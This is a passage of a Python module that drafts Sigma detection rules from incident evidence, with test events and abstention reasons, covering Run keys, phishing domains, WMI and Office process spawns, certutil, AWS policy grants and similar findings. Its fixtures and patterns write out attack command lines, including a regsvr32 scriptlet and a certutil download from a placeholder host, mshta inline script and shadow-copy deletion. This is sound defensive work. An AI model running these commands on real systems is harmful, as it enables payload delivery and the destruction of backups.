"""
Deterministic Sigma candidate generation from rule-matched case evidence (ADR-012, DE-1 to DE-4 for the behaviour
classes already expressible from existing observations).

Each ATT&CK rule match either becomes a candidate rule, built from a fixed template with values taken from the
evidence (never invented), or an abstention with a reason code. Every candidate is validated, tested against
positives derived from the evidence plus fixed variants and benign negatives, and given a heuristic false-positive
assessment. Nothing is stored, approved or deployed here; level is never inferred and defaults to informational.
"""

from __future__ import annotations

import hashlib
import re
import uuid
from typing import Any, Optional

import yaml

from app.modules.detection_engineering.validation.validator import rule_matches, validate_rule

GENERATOR_VERSION = "de-templates-v2"
_NAMESPACE = uuid.UUID("6f4b1b9e-2d8a-4f0e-9c1a-0a15e0de0012")
NOT_EFFECTIVENESS = ("Tested only against the examples shown. A valid, passing rule is not a proven one: "
                     "this is not a measured false-positive or detection rate.")
_DOMAIN_RE = re.compile(r"^[a-z0-9_-]{1,63}(\.[a-z0-9_-]{1,63})+$")  # no wildcard, escape or other Sigma metacharacter
# Shared or public hosting: an indicator rule on these would match routine traffic of many unrelated owners.
SHARED_HOSTING = ("google.com", "googleusercontent.com", "amazonaws.com", "cloudfront.net", "azurewebsites.net", "windows.net",
                  "sharepoint.com", "onedrive.live.com", "dropbox.com", "github.io", "githubusercontent.com", "blogspot.com",
                  "wordpress.com", "netlify.app", "vercel.app", "pages.dev", "workers.dev", "herokuapp.com", "firebaseapp.com",
                  "web.app", "appspot.com", "notion.site", "box.com", "wetransfer.com")
_PUBLIC_SUFFIX_PAIRS = frozenset({"co.uk", "com.au", "co.in", "co.jp", "com.br", "org.uk", "ac.uk", "gov.uk", "co.nz", "co.za"})

USER_WRITABLE = ("\\downloads\\", "\\appdata\\local\\temp\\", "\\appdata\\roaming\\", "\\users\\public\\", "\\desktop\\")

ABSTAIN_TEXT = {
    "INSUFFICIENT_EVIDENCE": "The incident's evidence verdict is insufficient, so no rule is offered.",
    "CONTRADICTORY_EVIDENCE": "The evidence disagrees and the conflict is unresolved, so no rule is offered.",
    "IOC_HASH_ONLY": "Only a single file hash links the records. A hash belongs in an EDR blocklist, not a behaviour rule.",
    "TOOL_ASSERTED_ONLY": "The finding rests only on a forensic tool's interpretation, which AISOP cannot verify.",
    "AGGREGATION_NOT_SUPPORTED": "Detecting this needs counting events over time, which this version of the rule subset does not support.",
    "LOGSOURCE_NOT_CATALOGUED": "The log format for this finding is not yet in the AISOP field catalogue.",
    "NO_PORTABLE_DISCRIMINATOR": "Nothing in the evidence separates this from routine activity except one-off values unique to this machine.",
    "NO_TEMPLATE": "No rule template exists for this finding yet.",
    "SHARED_HOSTING_DOMAIN": "The domain is on shared or public hosting used by many unrelated owners, so an indicator rule would match routine traffic.",
    "NO_WEB_ADDRESS": "certutil's download switch was seen without an http or https address (for example a cache clean-up, a network share or FTP); the rule covers web downloads only.",
    "OBSERVED_FORM_NOT_COVERED": "The portable rule for this finding would not match the case's own record (an unusual form of the switch, or a variant the rule leaves out on purpose), so none is offered.",
    "ROUTINE_ADMIN_ACTION": "Creating a cloud account is routine onboarding. Without a further discriminator in the evidence, a rule would alert on normal work.",
}
_ABSTAIN_BY_RULE = {
    "MAP-T1566.001-ATTACHMENT-ON-HOST": "IOC_HASH_ONLY",
    "MAP-T1055-TOOL-ASSERTED-INJECTION": "TOOL_ASSERTED_ONLY",
    "MAP-T1621-MFA-PUSH-BURST": "AGGREGATION_NOT_SUPPORTED",
    "MAP-T1136.003-CLOUD-ACCOUNT-CREATED": "ROUTINE_ADMIN_ACTION",
}


def serialize(rule: dict[str, Any]) -> str:
    """Stable Sigma YAML (safe_dump escapes any evidence value; key order is the template's)."""
    return yaml.safe_dump(rule, sort_keys=False, allow_unicode=False, default_flow_style=False, width=200)


def _rule(case_id: str, mapping: Any, title: str, description: str, logsource: dict[str, str],
          detection: dict[str, Any], falsepositives: list[str]) -> dict[str, Any]:
    seed = f"{case_id}|{mapping.rule_id}|{yaml.safe_dump(detection, sort_keys=True)}"
    tags = [f"attack.{t}" for t in mapping.tactics] + [f"attack.{mapping.technique_id.lower()}"]
    return {
        "title": title,
        "id": str(uuid.uuid5(_NAMESPACE, seed)),
        "status": "experimental",
        "description": description,
        "author": "AISOP candidate (not reviewed)",
        "logsource": logsource,
        "detection": detection,
        "falsepositives": falsepositives,
        "level": "informational",
        "tags": tags,
    }


def _registry_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                        events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    reg = next((o for o in evidence if o.evidence_type == "forensic.registry"), None)
    if reg is None:
        return None, "NO_TEMPLATE"
    host = str(reg.attributes.get("host", "")).lower()
    process = str(reg.attributes.get("process", "")).lower()
    image = next((o for o in incident_obs if o.evidence_type == "forensic.file" and str(o.attributes.get("host", "")).lower() == host
                  and process and str(o.attributes.get("path", "")).lower().endswith("\\" + process)), None)
    path = str(image.attributes.get("path", "")) if image else ""
    folder = next((f for f in USER_WRITABLE if f in path.lower()), None)
    if folder is None:
        return None, "NO_PORTABLE_DISCRIMINATOR"
    folder_shown = "\\" + "\\".join(p.capitalize() if p in ("downloads", "desktop") else p for p in folder.strip("\\").split("\\")) + "\\"
    rule = _rule(
        case_id, mapping,
        title="Run Key Written by a Program in a User-Writable Folder",
        description="Candidate from case evidence: a program running from a user-writable folder set a Run/RunOnce key, "
                    "so it starts at every logon. Requires analyst review.",
        logsource={"category": "registry_set", "product": "windows"},
        detection={
            "selection_key": {"TargetObject|contains": ["\\CurrentVersion\\Run\\", "\\CurrentVersion\\RunOnce\\"]},
            "selection_image": {"Image|contains": folder_shown},
            "condition": "selection_key and selection_image",
        },
        falsepositives=[f"Legitimate installers or updaters started from {folder_shown.strip(chr(92))} that register themselves at logon"],
    )
    tests = [
        {"name": "Observed in this case", "kind": "positive", "from_evidence": True,
         "event": {"TargetObject": str(reg.attributes.get("key", "")), "Image": path}},
        {"name": "Same behaviour, another user and program", "kind": "positive", "from_evidence": False,
         "event": {"TargetObject": "HKU\\S-1-5-21-1000\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Helper",
                   "Image": "C:\\Users\\alice" + folder_shown + "helper.exe"}},
        {"name": "Installed software adding a Run key", "kind": "negative", "from_evidence": False,
         "event": {"TargetObject": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\VendorUpdate",
                   "Image": "C:\\Program Files\\Vendor\\update.exe"}},
        {"name": "Same folder, ordinary settings key", "kind": "negative", "from_evidence": False,
         "event": {"TargetObject": "HKCU\\Software\\Vendor\\Settings\\LastOpened", "Image": "C:\\Users\\alice" + folder_shown + "setup.exe"}},
    ]
    return {"rule": rule, "tests": tests, "behaviour": "registry_persistence", "indicator": False,
            "evidence": [reg, image], "victim_values": [host, process, str(reg.attributes.get("key", "")).lower(), path.lower()]}, None


def _domain_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                      events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    dns = next((o for o in evidence if o.evidence_type == "network.dns" and o.attributes.get("query")), None)
    if dns is None:
        return None, "NO_TEMPLATE"
    domain = str(dns.attributes["query"]).strip().lower().rstrip(".")
    if not _DOMAIN_RE.match(domain) or domain in _PUBLIC_SUFFIX_PAIRS:
        return None, "NO_PORTABLE_DISCRIMINATOR"
    if any(domain == h or domain.endswith("." + h) for h in SHARED_HOSTING):
        return None, "SHARED_HOSTING_DOMAIN"
    rule = _rule(
        case_id, mapping,
        title=f"DNS Lookup of Phishing Domain {domain}",
        description="Indicator candidate from case evidence: a domain from a phishing e-mail was looked up after delivery. "
                    "An indicator rule matches only this domain and goes stale; review and retire it. Requires analyst review.",
        logsource={"category": "dns"},
        detection={
            "selection_exact": {"query": domain},
            "selection_subdomain": {"query|endswith": "." + domain},
            "condition": "selection_exact or selection_subdomain",
        },
        falsepositives=["Security staff researching the domain", "The domain is later reused by a legitimate owner"],
    )
    tests = [
        {"name": "Observed in this case", "kind": "positive", "from_evidence": True, "event": {"query": str(dns.attributes["query"])}},
        {"name": "Subdomain of the same domain", "kind": "positive", "from_evidence": False, "event": {"query": "cdn." + domain}},
        {"name": "Unrelated popular domain", "kind": "negative", "from_evidence": False, "event": {"query": "www.microsoft.com"}},
        {"name": "Look-alike that only ends the same way", "kind": "negative", "from_evidence": False, "event": {"query": "not" + domain}},
        {"name": "Sibling under the same parent domain", "kind": "negative", "from_evidence": False,
         "event": {"query": "other-site." + domain.split(".", 1)[1] if domain.count(".") >= 2 else "other-site." + domain.rsplit(".", 1)[-1]}},
    ]
    return {"rule": rule, "tests": tests, "behaviour": "domain_indicator", "indicator": True, "evidence": [dns], "victim_values": []}, None


# The interpreters EP-T1047-WMI-PROVIDER-SPAWN matches (correlation/mitre_endpoint.py _wmi_spawn); kept in step with that rule.
WMI_CHILDREN = ("\\cmd.exe", "\\powershell.exe", "\\pwsh.exe", "\\wscript.exe", "\\cscript.exe", "\\mshta.exe", "\\rundll32.exe",
                "\\regsvr32.exe")


def _source_field(event: Any, name: str) -> str:
    return next((v for k, v in getattr(event, "source_fields", ()) if k == name), "")


def _wmi_spawn_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                         events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    """Process lineage (DE-0): a script interpreter whose parent is the WMI provider host. Parent and child image only."""
    keys = set(mapping.evidence_keys)
    ev = next((e for e in events if e.event_key in keys and e.process_name
               and _source_field(e, "ParentImage").lower().endswith("\\wmiprvse.exe")), None)
    if ev is None:
        return None, "NO_TEMPLATE"
    parent = _source_field(ev, "ParentImage")
    child = str(ev.process_name)
    rule = _rule(
        case_id, mapping,
        title="Script Interpreter Started by the WMI Provider Host",
        description="Candidate from case evidence: a command or script interpreter was started by WmiPrvSE.exe, which is how "
                    "WMI-based remote execution and WMI event subscriptions run code. Requires analyst review.",
        logsource={"category": "process_creation", "product": "windows"},
        detection={
            "selection_parent": {"ParentImage|endswith": "\\WmiPrvSE.exe"},
            "selection_child": {"Image|endswith": list(WMI_CHILDREN)},
            "condition": "selection_parent and selection_child",
        },
        falsepositives=["Configuration management, inventory or monitoring software that runs scripts through WMI"],
    )
    tests = [
        {"name": "Observed in this case (parent and process name from the record)", "kind": "positive", "from_evidence": True,
         "event": {"ParentImage": parent, "Image": "C:\\Windows\\System32\\" + child}},
        {"name": "Another interpreter started the same way", "kind": "positive", "from_evidence": False,
         "event": {"ParentImage": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe", "Image": "C:\\Windows\\System32\\mshta.exe"}},
        {"name": "The same interpreter started by a user from Explorer", "kind": "negative", "from_evidence": False,
         "event": {"ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\" + child}},
        {"name": "WMI starting an ordinary program", "kind": "negative", "from_evidence": False,
         "event": {"ParentImage": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe", "Image": "C:\\Program Files\\Vendor\\agent.exe"}},
        {"name": "Parent whose name only ends the same way", "kind": "negative", "from_evidence": False,
         "event": {"ParentImage": "C:\\Tools\\NotWmiPrvSE.exe", "Image": "C:\\Windows\\System32\\" + child}},
    ]
    victim = [str(ev.host or "").lower(), str(ev.user or "").lower(), str(ev.command_line or "").lower()]
    return {"rule": rule, "tests": tests, "behaviour": "process_lineage", "indicator": False, "evidence": [ev], "victim_values": victim}, None


# The pairs EP-T1204.002-OFFICE-SPAWNS-INTERPRETER matches (correlation/mitre_endpoint.py); a unit test keeps the two in step.
OFFICE_PARENTS_SHOWN = ("\\WINWORD.EXE", "\\EXCEL.EXE", "\\POWERPNT.EXE", "\\OUTLOOK.EXE", "\\MSACCESS.EXE", "\\MSPUB.EXE", "\\ONENOTE.EXE")
OFFICE_CHILDREN_SHOWN = WMI_CHILDREN + ("\\certutil.exe",)


def _office_spawn_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                            events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    """Process lineage (ADR-019): an Office program started a script interpreter. Parent and child image only."""
    keys = set(mapping.evidence_keys)
    hits = [e for e in events if e.event_key in keys and e.process_name and _source_field(e, "ParentImage")]
    if not hits:
        return None, "NO_TEMPLATE"
    # The mapping reads the parent's name after any path separator; the portable rule needs a full path ending in it.
    # Use only a record the rule itself matches, otherwise abstain rather than show a draft that fails its own test.
    parents = tuple(p.lower() for p in OFFICE_PARENTS_SHOWN)
    ev = next((e for e in hits if _source_field(e, "ParentImage").lower().endswith(parents)
               and ("\\" + str(e.process_name).lower()) in tuple(c.lower() for c in OFFICE_CHILDREN_SHOWN)), None)
    if ev is None:
        return None, "OBSERVED_FORM_NOT_COVERED"
    parent = _source_field(ev, "ParentImage")
    child = str(ev.process_name)
    rule = _rule(
        case_id, mapping,
        title="Office Program Starting a Script Interpreter",
        description="Candidate from case evidence: an Office program started a command shell, script host or proxy binary, the "
                    "usual first step after a malicious document or attachment is opened. Not covered: browsers, Office "
                    "programs renamed or run from another name, and children outside the listed interpreters. Requires analyst review.",
        logsource={"category": "process_creation", "product": "windows"},
        detection={
            "selection_parent": {"ParentImage|endswith": list(OFFICE_PARENTS_SHOWN)},
            "selection_child": {"Image|endswith": list(OFFICE_CHILDREN_SHOWN)},
            "condition": "selection_parent and selection_child",
        },
        falsepositives=["Macros or add-ins used for legitimate work that start a script"],
    )
    tests = [
        {"name": "Observed in this case (parent and process name from the record)", "kind": "positive", "from_evidence": True,
         "event": {"ParentImage": parent, "Image": "C:\\Windows\\System32\\" + child}},
        {"name": "Another Office program and interpreter", "kind": "positive", "from_evidence": False,
         "event": {"ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\wscript.exe"}},
        {"name": "Office starting its print helper", "kind": "negative", "from_evidence": False,
         "event": {"ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\splwow64.exe"}},
        {"name": "The same interpreter started by a user from Explorer", "kind": "negative", "from_evidence": False,
         "event": {"ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\" + child}},
        {"name": "Parent whose name only ends like Word", "kind": "negative", "from_evidence": False,
         "event": {"ParentImage": "C:\\Tools\\notwinword.exe", "Image": "C:\\Windows\\System32\\" + child}},
    ]
    victim = [str(ev.host or "").lower(), str(ev.user or "").lower(), str(ev.command_line or "").lower()]
    return {"rule": rule, "tests": tests, "behaviour": "process_lineage", "indicator": False, "evidence": [ev], "victim_values": victim}, None


def _certutil_download_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                                 events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    """certutil asked to fetch a URL (its URL-cache or CTL verification switch). The URL itself stays out of the rule."""
    keys = set(mapping.evidence_keys)
    hits = [e for e in events if e.event_key in keys and str(e.process_name or "").lower() == "certutil.exe" and e.command_line]
    if not hits:
        return None, "NO_TEMPLATE"
    ev = next((e for e in hits if any(s in str(e.command_line).lower() for s in ("http://", "https://"))), None)
    if ev is None:
        return None, "NO_WEB_ADDRESS"
    rule = _rule(
        case_id, mapping,
        title="Certutil Fetching a File from a URL",
        description="Candidate from case evidence: certutil.exe was given its URL-cache or CTL-verification switch together with "
                    "an http or https address, a known way to download tools with a signed system binary. Not covered: a renamed "
                    "copy of certutil, and downloads from FTP or a network share. Requires analyst review.",
        logsource={"category": "process_creation", "product": "windows"},
        detection={
            "selection_image": {"Image|endswith": "\\certutil.exe"},
            "selection_switch": {"CommandLine|contains": ["-urlcache", "/urlcache", "-verifyctl", "/verifyctl"]},
            "selection_url": {"CommandLine|contains": ["http://", "https://"]},
            "condition": "selection_image and selection_switch and selection_url",
        },
        falsepositives=["Administrators testing certificate revocation or CRL download with certutil",
                        "An address whose path happens to contain /urlcache or /verifyctl"],
    )
    tests = [
        {"name": "Observed in this case (command line from the record)", "kind": "positive", "from_evidence": True,
         "event": {"Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": str(ev.command_line)}},
        {"name": "The CTL-verification switch with an HTTPS address", "kind": "positive", "from_evidence": False,
         "event": {"Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -verifyctl -f -split https://files.example.net/tool.bin"}},
        {"name": "Clearing the URL cache, no address", "kind": "negative", "from_evidence": False,
         "event": {"Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache * delete"}},
        {"name": "Ordinary certificate dump", "kind": "negative", "from_evidence": False,
         "event": {"Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -dump C:\\certs\\server.cer"}},
        {"name": "Another program downloading", "kind": "negative", "from_evidence": False,
         "event": {"Image": "C:\\Program Files\\Vendor\\updater.exe", "CommandLine": "updater.exe --urlcache https://updates.example.com/x"}},
    ]
    victim = [str(ev.host or "").lower(), str(ev.user or "").lower(), str(ev.command_line or "").lower()]
    return {"rule": rule, "tests": tests, "behaviour": "signed_binary_download", "indicator": False, "evidence": [ev], "victim_values": victim}, None


# AWS CloudTrail is the first catalogued cloud source; other providers' calls stay LOGSOURCE_NOT_CATALOGUED.
AWS_ATTACH_POLICY = {"attachuserpolicy": "AttachUserPolicy", "attachrolepolicy": "AttachRolePolicy", "attachgrouppolicy": "AttachGroupPolicy"}
# AWS-managed policies with administrative power: full access, full IAM control, or all services except IAM (PowerUserAccess).
# The rule matches the policy name, so a customer policy with the same name matches too. Attaching any other policy is routine work.
PRIVILEGED_AWS_POLICIES = ("AdministratorAccess", "IAMFullAccess", "PowerUserAccess")
# Other AWS IAM calls the mapping accepts that have no template yet (not a catalogue gap).
AWS_OTHER_GRANTS = frozenset({"putuserpolicy", "createaccesskey"})


def _cloud_role_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                          events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    """A privileged AWS-managed policy attached to a user, role or group (CloudTrail). The principal stays out of the rule."""
    cloud = [o for o in evidence if o.evidence_type.startswith("cloud.")]
    if not cloud:
        return None, "NO_TEMPLATE"
    privileged = {p.lower() for p in PRIVILEGED_AWS_POLICIES}
    action_of = lambda o: str(o.attributes.get("action", "")).strip().lower()
    role_of = lambda o: str(o.attributes.get("role", "")).strip().rsplit("/", 1)[-1]
    obs = next((o for o in cloud if action_of(o) in AWS_ATTACH_POLICY and role_of(o).lower() in privileged), None)
    if obs is None:
        if any(action_of(o) in AWS_ATTACH_POLICY for o in cloud):
            return None, "NO_PORTABLE_DISCRIMINATOR"
        if any(action_of(o) in AWS_OTHER_GRANTS for o in cloud):
            return None, "NO_TEMPLATE"
        return None, "LOGSOURCE_NOT_CATALOGUED"
    action, role = action_of(obs), role_of(obs)
    rule = _rule(
        case_id, mapping,
        title="Administrative AWS Policy Attached to an Identity",
        description="Candidate from case evidence: a policy named like an AWS-managed administrative policy (AdministratorAccess, "
                    "IAMFullAccess or PowerUserAccess) was attached to a user, role or group, giving it broad control. Not covered: "
                    "inline policies (Put*Policy), policy versions (CreatePolicyVersion, SetDefaultPolicyVersion), trust policy "
                    "changes (UpdateAssumeRolePolicy) and custom administrator-equivalent policies. Requires analyst review.",
        logsource={"product": "aws", "service": "cloudtrail"},
        detection={
            "selection": {
                "eventSource": "iam.amazonaws.com",
                "eventName": list(AWS_ATTACH_POLICY.values()),
                "requestParameters.policyArn|endswith": ["/" + p for p in PRIVILEGED_AWS_POLICIES],
            },
            "condition": "selection",
        },
        falsepositives=["Authorised administrators granting access through an approved change",
                        "Failed calls are matched too: this rule subset cannot test that errorCode is absent",
                        "A customer-managed policy that reuses one of these names"],
    )
    arn = "arn:aws:iam::aws:policy/"
    tests = [
        {"name": "Observed in this case (call and policy from the record)", "kind": "positive", "from_evidence": True,
         "event": {"eventSource": "iam.amazonaws.com", "eventName": AWS_ATTACH_POLICY[action], "requestParameters.policyArn": arn + role}},
        {"name": "Full IAM control attached to a role", "kind": "positive", "from_evidence": False,
         "event": {"eventSource": "iam.amazonaws.com", "eventName": "AttachRolePolicy", "requestParameters.policyArn": arn + "IAMFullAccess"}},
        {"name": "Read-only policy attached", "kind": "negative", "from_evidence": False,
         "event": {"eventSource": "iam.amazonaws.com", "eventName": "AttachUserPolicy", "requestParameters.policyArn": arn + "ReadOnlyAccess"}},
        {"name": "Customer policy whose name only ends the same way", "kind": "negative", "from_evidence": False,
         "event": {"eventSource": "iam.amazonaws.com", "eventName": "AttachUserPolicy",
                   "requestParameters.policyArn": "arn:aws:iam::111122223333:policy/NotAdministratorAccess"}},
        {"name": "The same policy detached", "kind": "negative", "from_evidence": False,
         "event": {"eventSource": "iam.amazonaws.com", "eventName": "DetachUserPolicy", "requestParameters.policyArn": arn + role}},
    ]
    victim = [str(obs.attributes.get(k, "")).lower() for k in ("actor", "resource", "account", "source_ip")]
    return {"rule": rule, "tests": tests, "behaviour": "cloud_privilege_grant", "indicator": False, "evidence": [obs], "victim_values": victim}, None


# Command-line findings (DE-0, table-driven): program name plus the switches that make the finding, never a victim value.
# Each list is a portable subset of the mapping's own pattern; when the case's record is outside that subset, the finding
# abstains (OBSERVED_FORM_NOT_COVERED) instead of offering a rule that fails its own test.
SYS32 = "C:\\Windows\\System32\\"
_CMD_SPECS: dict[str, dict[str, Any]] = {
    "MAP-T1564.003-POWERSHELL-HIDDEN-WINDOW": {
        "exes": ("powershell.exe", "pwsh.exe"),
        "title": "PowerShell Started with a Hidden Window",
        "description": "Candidate from case evidence: PowerShell was told to hide its window, which keeps a script out of the "
                       "user's sight. Not covered: extra spaces or tabs between the switch and its value.",
        "selections": {"selection_switch": {"CommandLine|contains": ["-w hidden", "-win hidden", "-window hidden", "-windowstyle hidden"]}},
        "falsepositives": ["Management and logon scripts that run PowerShell without a visible window"],
        "behaviour": "hidden_execution",
        "positive": ("pwsh.exe", "pwsh -WindowStyle Hidden -NoProfile -File C:\\ProgramData\\task.ps1"),
        "negatives": [("PowerShell with a normal window", "powershell.exe", "powershell -WindowStyle Normal -File C:\\Scripts\\report.ps1"),
                      ("A script whose name contains the word hidden", "powershell.exe", "powershell -File C:\\Scripts\\list-hidden-files.ps1"),
                      ("Another program with the same switch", "launcher.exe", "launcher.exe -w hidden")],
    },
    "MAP-T1059.001-POWERSHELL-ENCODED": {
        "exes": ("powershell.exe", "pwsh.exe"),
        "title": "PowerShell Given an Encoded Command",
        "description": "Candidate from case evidence: PowerShell received its command as Base64 text, which hides what it runs "
                       "from a quick look at the command line. Not covered: tabs or several spaces before the encoded text.",
        "selections": {"selection_switch": {"CommandLine|contains": ["-e ", "-ec ", "-en ", "-enc ", "-enco ", "-encod ", "-encode ",
                                                                     "-encoded ", "-encodedcommand "]}},
        "falsepositives": ["Management agents and installers that pass scripts to PowerShell in encoded form",
                           "A script's own -e argument given after -File or -Command (the rule cannot check for Base64 text)"],
        "behaviour": "obfuscated_execution",
        "positive": ("pwsh.exe", "pwsh -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AA=="),
        "negatives": [("Execution policy switch, no encoded text", "powershell.exe", "powershell -ExecutionPolicy Bypass -File C:\\Scripts\\a.ps1"),
                      ("Plain inline command", "powershell.exe", "powershell -Command Get-Date"),
                      ("Another program with the same switch", "tool.exe", "tool.exe -enc QUJDREVGR0g=")],
    },
    "EP-T1053.005-SCHTASKS-CREATE": {
        "exes": ("schtasks.exe",),
        "title": "Scheduled Task Created to Run a Script or From a User-Writable Folder",
        "description": "Candidate from case evidence: schtasks created a task whose action starts a script interpreter or a "
                       "program in a user-writable folder, a common way to keep malware running. Tasks for installed software "
                       "are left out on purpose. Not covered: an action on a network share, and tasks defined by an /xml file.",
        "selections": {"selection_create": {"CommandLine|contains": "/create"},
                       "selection_action": {"CommandLine|contains": ["powershell", "pwsh", "cmd /c", "cmd.exe /c", "mshta", "wscript",
                                                                     "cscript", "rundll32", "\\appdata\\", "\\users\\public\\",
                                                                     "\\temp\\", "\\downloads\\", "%appdata%", "%localappdata%",
                                                                     "%temp%", "\\programdata\\"]}},
        "falsepositives": ["Administrators scheduling maintenance scripts", "Per-user updaters installed under AppData",
                           "A task whose name contains an interpreter word, such as PowerShell", "Installers staging in C:\\Windows\\Temp"],
        "behaviour": "scheduled_task_persistence",
        "positive": ("schtasks.exe", "schtasks /create /sc onlogon /tn Updater /tr \"C:\\Users\\dave\\AppData\\Roaming\\upd.exe\""),
        "negatives": [("Task for installed software", "schtasks.exe", "schtasks /create /sc daily /tn VendorUpdate /tr \"C:\\Program Files\\Vendor\\update.exe\""),
                      ("Listing tasks", "schtasks.exe", "schtasks /query /fo list"),
                      ("Another program with similar arguments", "taskhelper.exe", "taskhelper.exe /create powershell")],
    },
    "EP-T1218.005-MSHTA-SCRIPT-OR-REMOTE": {
        "exes": ("mshta.exe",),
        "title": "Mshta Running Inline Script or a Remote Address",
        "description": "Candidate from case evidence: mshta.exe was given inline script or a web address, a way to run code "
                       "through a signed system binary, or an .hta file opened from a user-writable folder. Not covered: an .hta on a network share. "
                       ".hta files in installed-software folders are left out on purpose, because line-of-business applications use them.",
        "selections": {"selection_target": {"CommandLine|contains": ["vbscript:", "javascript:", "http://", "https://"]},
                       "selection_hta": {"CommandLine|contains": ".hta"},
                       "selection_writable": {"CommandLine|contains": ["\\downloads\\", "\\appdata\\", "\\temp\\", "\\users\\public\\",
                                                                       "\\desktop\\"]}},
        "condition": "selection_image and (selection_target or (selection_hta and selection_writable))",
        "falsepositives": ["Internal web applications launched through mshta from an intranet address"],
        "behaviour": "proxy_execution",
        "positive": ("mshta.exe", "mshta.exe vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run \"\"calc\"\"\")(window.close)"),
        "negatives": [("Local HTML application", "mshta.exe", "mshta.exe C:\\Program Files\\Vendor\\app.hta"),
                      ("Mshta with no argument", "mshta.exe", "mshta.exe"),
                      ("Browser opening a web address", "msedge.exe", "msedge.exe https://intranet.example.com/")],
    },
    "EP-T1218.010-REGSVR32-SCRIPTLET": {
        "exes": ("regsvr32.exe",),
        "title": "Regsvr32 Loading a Scriptlet or a Remote Address",
        "description": "Candidate from case evidence: regsvr32.exe was given a scriptlet switch or a web address, a known way "
                       "to run script through a signed system binary.",
        "selections": {"selection_target": {"CommandLine|contains": ["/i:", "-i:", "scrobj", "http://", "https://"]}},
        "falsepositives": ["Installers that register components with an install string"],
        "behaviour": "proxy_execution",
        "positive": ("regsvr32.exe", "regsvr32 /s /n /u /i:https://files.example.net/a.sct scrobj.dll"),
        "negatives": [("Ordinary DLL registration", "regsvr32.exe", "regsvr32 /s C:\\Program Files\\Vendor\\component.dll"),
                      ("Unregistering a DLL", "regsvr32.exe", "regsvr32 /u /s C:\\Windows\\System32\\old.dll"),
                      ("Another program with the same switch", "setup.exe", "setup.exe /i:https://x.example/a")],
    },
    "EP-T1490-INHIBIT-RECOVERY": {
        "exes": ("vssadmin.exe", "wbadmin.exe", "bcdedit.exe", "wmic.exe"),
        "own_images": True,
        "title": "Shadow Copies, Backups or Boot Recovery Removed",
        "description": "Candidate from case evidence: a built-in tool deleted shadow copies or backup catalogues, or turned off "
                       "recovery at boot, which ransomware does before encrypting so the victim cannot roll back. Not covered: "
                       "extra spaces inside the switches, and the same actions through PowerShell or WMI scripts.",
        "selections": {"selection_vssadmin": {"Image|endswith": "\\vssadmin.exe", "CommandLine|contains": "delete shadows"},
                       "selection_wbadmin": {"Image|endswith": "\\wbadmin.exe",
                                             "CommandLine|contains": ["delete catalog", "delete systemstatebackup", "delete backup"]},
                       "selection_bcdedit": {"Image|endswith": "\\bcdedit.exe",
                                             "CommandLine|contains": ["recoveryenabled no", "bootstatuspolicy ignoreallfailures"]},
                       "selection_wmic": {"Image|endswith": "\\wmic.exe", "CommandLine|contains": "shadowcopy delete"}},
        "condition": "1 of selection_*",
        "falsepositives": ["Storage administrators cleaning up old shadow copies or backups"],
        "behaviour": "recovery_inhibition",
        "positive": ("bcdedit.exe", "bcdedit /set {default} recoveryenabled No"),
        "negatives": [("Listing shadow copies", "vssadmin.exe", "vssadmin list shadows"),
                      ("Reading the boot configuration", "bcdedit.exe", "bcdedit /enum"),
                      ("Another program with the same words", "cleanup.exe", "cleanup.exe delete shadows")],
    },
    "EP-T1140-CERTUTIL-DECODE": {
        "exes": ("certutil.exe",),
        "title": "Certutil Decoding a File",
        "description": "Candidate from case evidence: certutil.exe decoded a Base64 or hex file, a way to unpack a payload "
                       "that arrived disguised as text. Not covered: a renamed copy of certutil.",
        "selections": {"selection_switch": {"CommandLine|contains": ["-decode ", "/decode ", "-decodehex ", "/decodehex "]}},
        "falsepositives": ["Administrators converting certificate files with certutil"],
        "behaviour": "payload_decoding",
        "positive": ("certutil.exe", "certutil -decodehex C:\\Users\\Public\\p.hex C:\\Users\\Public\\p.dll"),
        "negatives": [("Encoding, not decoding", "certutil.exe", "certutil -encode C:\\certs\\a.cer C:\\certs\\a.b64"),
                      ("Ordinary certificate dump", "certutil.exe", "certutil -dump C:\\certs\\server.cer"),
                      ("Another program with the same switch", "converter.exe", "converter.exe -decode in.txt out.bin")],
    },
    "EP-T1070.001-LOG-CLEARED": {
        "exes": ("wevtutil.exe",),
        "title": "Event Log Cleared with Wevtutil",
        "description": "Candidate from case evidence: wevtutil cleared a Windows event log, which removes the record of what "
                       "happened. Not covered: Security event 1102 itself (a different log source) and logs cleared through "
                       "PowerShell or the Event Viewer.",
        "selections": {"selection_clear": {"CommandLine|contains": [" cl ", " clear-log "]}},
        "falsepositives": ["Administrators clearing a log during maintenance or testing"],
        "behaviour": "log_clearing",
        "positive": ("wevtutil.exe", "wevtutil.exe clear-log Security"),
        "negatives": [("Querying a log", "wevtutil.exe", "wevtutil qe Security /c:5"),
